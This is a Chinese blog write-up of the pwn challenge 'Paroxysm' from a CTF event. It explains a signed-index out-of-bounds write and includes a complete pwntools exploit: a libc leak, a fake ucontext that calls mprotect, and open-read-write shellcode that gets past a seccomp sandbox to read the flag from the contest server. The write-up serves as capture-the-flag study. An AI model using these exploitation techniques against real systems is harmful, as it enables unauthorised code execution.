---
title: "Paroxysm｜极客大挑战 WP"
date: "2026-12-12T00:00:00+08:00"
draft: false
summary: "第十七届极客大挑战 Pwn / Week3，Paroxysm 解题记录。"
description: "第十七届极客大挑战 · Pwn / Week3"
author: "Shamirsol / Stimecho"
categories: ["日常学习"]
tags: ["CTF", "Pwn", "极客大挑战"]
competition: "geek-17"
competition_order: 14
challenge: "Paroxysm"
discipline: "Pwn"
week: "Week3"
ShowToc: true
ShowPostNavLinks: true
---

IDA里面一堆未命名函数怪不好看的，

```python
unsigned __int64 __fastcall sub_1972(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5, __int64 a6)
{
  __int64 v7; // [rsp+0h] [rbp-90h] BYREF
  __int16 n32; // [rsp+10h] [rbp-80h] BYREF
  char v9; // [rsp+12h] [rbp-7Eh]
  char v10; // [rsp+13h] [rbp-7Dh]
  int v11; // [rsp+14h] [rbp-7Ch]
  __int16 n21; // [rsp+18h] [rbp-78h]
  char v13; // [rsp+1Ah] [rbp-76h]
  char v14; // [rsp+1Bh] [rbp-75h]
  int n59; // [rsp+1Ch] [rbp-74h]
  __int16 n6; // [rsp+20h] [rbp-70h]
  char v17; // [rsp+22h] [rbp-6Eh]
  char v18; // [rsp+23h] [rbp-6Dh]
  unsigned int v19; // [rsp+24h] [rbp-6Ch]
  __int16 n21_1; // [rsp+28h] [rbp-68h]
  char v21; // [rsp+2Ah] [rbp-66h]
  char v22; // [rsp+2Bh] [rbp-65h]
  int n322; // [rsp+2Ch] [rbp-64h]
  __int16 n6_1; // [rsp+30h] [rbp-60h]
  char v25; // [rsp+32h] [rbp-5Eh]
  char v26; // [rsp+33h] [rbp-5Dh]
  unsigned int v27; // [rsp+34h] [rbp-5Ch]
  __int16 n21_2; // [rsp+38h] [rbp-58h]
  char v29; // [rsp+3Ah] [rbp-56h]
  char v30; // [rsp+3Bh] [rbp-55h]
  int n57; // [rsp+3Ch] [rbp-54h]
  __int16 n6_2; // [rsp+40h] [rbp-50h]
  char v33; // [rsp+42h] [rbp-4Eh]
  char v34; // [rsp+43h] [rbp-4Dh]
  unsigned int v35; // [rsp+44h] [rbp-4Ch]
  __int16 n21_3; // [rsp+48h] [rbp-48h]
  char v37; // [rsp+4Ah] [rbp-46h]
  char v38; // [rsp+4Bh] [rbp-45h]
  int n58; // [rsp+4Ch] [rbp-44h]
  __int16 n6_3; // [rsp+50h] [rbp-40h]
  char v41; // [rsp+52h] [rbp-3Eh]
  char v42; // [rsp+53h] [rbp-3Dh]
  unsigned int v43; // [rsp+54h] [rbp-3Ch]
  __int16 n21_4; // [rsp+58h] [rbp-38h]
  char v45; // [rsp+5Ah] [rbp-36h]
  char v46; // [rsp+5Bh] [rbp-35h]
  int n56; // [rsp+5Ch] [rbp-34h]
  __int16 n6_4; // [rsp+60h] [rbp-30h]
  char v49; // [rsp+62h] [rbp-2Eh]
  char v50; // [rsp+63h] [rbp-2Dh]
  unsigned int v51; // [rsp+64h] [rbp-2Ch]
  __int16 n21_5; // [rsp+68h] [rbp-28h]
  char v53; // [rsp+6Ah] [rbp-26h]
  char v54; // [rsp+6Bh] [rbp-25h]
  int n435; // [rsp+6Ch] [rbp-24h]
  __int16 n6_5; // [rsp+70h] [rbp-20h]
  char v57; // [rsp+72h] [rbp-1Eh]
  char v58; // [rsp+73h] [rbp-1Dh]
  unsigned int v59; // [rsp+74h] [rbp-1Ch]
  __int16 n6_6; // [rsp+78h] [rbp-18h]
  char v61; // [rsp+7Ah] [rbp-16h]
  char v62; // [rsp+7Bh] [rbp-15h]
  int n2147418112; // [rsp+7Ch] [rbp-14h]
  unsigned __int64 v64; // [rsp+88h] [rbp-8h]

  v64 = __readfsqword(0x28u);
  n32 = 32;
  v9 = 0;
  v10 = 0;
  v11 = 0;
  n21 = 21;
  v13 = 0;
  v14 = 1;
  n59 = 59;
  n6 = 6;
  v17 = 0;
  v18 = 0;
  v19 = 0x80000000;
  n21_1 = 21;
  v21 = 0;
  v22 = 1;
  n322 = 322;
  n6_1 = 6;
  v25 = 0;
  v26 = 0;
  v27 = 0x80000000;
  n21_2 = 21;
  v29 = 0;
  v30 = 1;
  n57 = 57;
  n6_2 = 6;
  v33 = 0;
  v34 = 0;
  v35 = 0x80000000;
  n21_3 = 21;
  v37 = 0;
  v38 = 1;
  n58 = 58;
  n6_3 = 6;
  v41 = 0;
  v42 = 0;
  v43 = 0x80000000;
  n21_4 = 21;
  v45 = 0;
  v46 = 1;
  n56 = 56;
  n6_4 = 6;
  v49 = 0;
  v50 = 0;
  v51 = 0x80000000;
  n21_5 = 21;
  v53 = 0;
  v54 = 1;
  n435 = 435;
  n6_5 = 6;
  v57 = 0;
  v58 = 0;
  v59 = 0x80000000;
  n6_6 = 6;
  v61 = 0;
  v62 = 0;
  n2147418112 = 2147418112;
  LOWORD(v7) = 14;
  prctl(38, 1, 0, 0, 0, a6, v7, &n32);
  if ( prctl(22, 2, &v7) )
  {
    puts("  seccomp unavailable.");
    exit(1);
  }
  return v64 - __readfsqword(0x28u);
}
```

上面那个是沙箱，我肯定不是看那个函数，我是看到这个函数才知道有沙箱然后去seccomp-tools dump查的沙箱，我懒得截图了，肯定禁止了我的excve得用ORW而这题我理解为SROP与shellcode联合解开，SROP调用mprotect改出一处可读写可执行的地方，其实也就用到了ucontext，是不是严格的SROP我也不知道，执行位于那边的shellcode，那片地方也很好得到，程序豆给我地址了我不用那肯定是不礼貌的。而关键漏洞在creat和edit里面，我先说creat:

create 的时候程序:

- 申请一大块内存,地址打印给我
- 拿这块内存当栈,搭一个新的"执行上下文",并把一段固定代码设成入口 这是 perform 时逃逸的"演员"
- 顺手在内存的"剧本区"写了三个 8 字节数字当初始值,其中:
    - 第 2 个格子 = puts 函数的真实地址(泄漏 libc 的钥匙)
    - 第 3 个格子 = 演员代码的地址

演员表演完执行 ret,会走到 libc 里一小段收尾代码，这段代码只干一件事:从某个格子取一个"接着去哪儿"的地址,跳过去。这个格子就是漏洞入口

然后我说edit：

edit 让我输入"格子编号",检查写的是 ：编号 + 1 <= 511。看着正常,但编号输入的是有符号数，而我上面说的“接着去哪儿”的那儿地址正好就是第-1格，知道这个漏洞后，我们可用控制CPU（经典负编号漏洞）

而我们的解题逻辑也就呈现出来了，先泄露拿到库函数位置，然后伪造ucontext执行mprotect让一块内存可执行，mprotect 执行完会 ret,从栈上取下一条地址 —— 那里填我写的 shellcode 地址，于是控制流执行我的代码，代码ORW读取表演谢幕后的致辞：flag

exp:

```python
from pwn import *
context(arch = 'amd64' , os = 'Linux')
libc = ELF('./libc.so.6')
io = remote('nc1.ctfplus.cn',25038)

# create 打印舞台基址,同时把puts写进第 1 格
io.sendlineafter(b'> ', b'1')
io.recvuntil(b'stage mapped at ')
base = int(io.recvuntil(b',', drop=True), 16)

# inspect 读第 1 格 -> libc 基址
io.sendlineafter(b'> ', b'3')
io.sendlineafter(b'offset: ', b'8')
io.sendlineafter(b'length: ', b'8')
toks = []
while len(toks) < 8:
    toks = [t for t in io.recvline().decode().split() if len(t) == 2 and all(c in '0123456789abcdef' for c in t)]
libc_base = u64(bytes.fromhex(''.join(toks[:8]))) - libc.sym['puts']

mprotect = libc_base + libc.sym['mprotect']

rec      = base + 0xfff8
ret_slot = rec + 0x40
sc_addr  = rec + 0x80
uc_addr  = rec + 0x200
stk_addr = rec + 0x800
buf_addr = rec + 0x900

# 修好栈后ORW
sc = asm('''
mov rsp, %d
mov rax, %d
push rax
mov rax, %d
push rax
mov rdi, rsp
xor esi, esi
xor edx, edx
mov eax, 2
syscall
mov edi, eax
mov rsi, %d
mov edx, 0x100
xor eax, eax
syscall
test eax, eax
jle 1f
mov edx, eax
mov edi, 1
mov eax, 1
syscall
1:
''' % (stk_addr, u64(b'f/flag\x00\x00'), u64(b'/home/ct'), buf_addr))

# ret 槽存 shellcode 地址,mprotect 返回时 ret 到这里
io.sendlineafter(b'> ', b'2')
io.sendlineafter(b'index: ', str((ret_slot - rec) // 8).encode())
io.sendlineafter(b'value: ', str(sc_addr).encode())

for i in range(0, len(sc), 8):
    io.sendlineafter(b'> ', b'2')
    io.sendlineafter(b'index: ', str((sc_addr + i - rec) // 8).encode())
    io.sendlineafter(b'value: ', str(u64(sc[i:i+8].ljust(8, b'\x00'))).encode())

# 假 ucontext:setcontext 直接以 mprotect(页基址, 0x12000, 7) 开场
x87 = p16(0x037f) + p16(0) + p16(0xffff) + p16(0) + p64(0) + p64(0) + p32(0x1f80)

uc = bytearray(0x400)
uc[0x68:0x70] = p64(base)           # rdi = 页基址
uc[0x70:0x78] = p64(0x12000)        # rsi = 长度
uc[0x88:0x90] = p64(7)              # rdx = 可读|可写|可执行
uc[0xa0:0xa8] = p64(ret_slot)       # rsp 指向 ret 槽
uc[0xa8:0xb0] = p64(mprotect)       # rip = mprotect
uc[0xe0:0xe8] = p64(uc_addr + 0x300)
uc[0x1c0:0x1c8] = p64(0x1f80)
uc[0x300:0x31c] = x87
for i in range(0, len(uc), 8):
    val = u64(uc[i:i+8])
    if val:
        io.sendlineafter(b'> ', b'2')
        io.sendlineafter(b'index: ', str((uc_addr + i - rec) // 8).encode())
        io.sendlineafter(b'value: ', str(val).encode())

# 第 -1 格 = 假 ucontext 地址
io.sendlineafter(b'> ', b'2')
io.sendlineafter(b'index: ', b'-1')
io.sendlineafter(b'value: ', str(uc_addr).encode())

io.sendlineafter(b'> ', b'4')
io.interactive()
```

geek的题都很有巧思，发现巧思后写题是很顺利的，但是没发现巧思就得想半天了
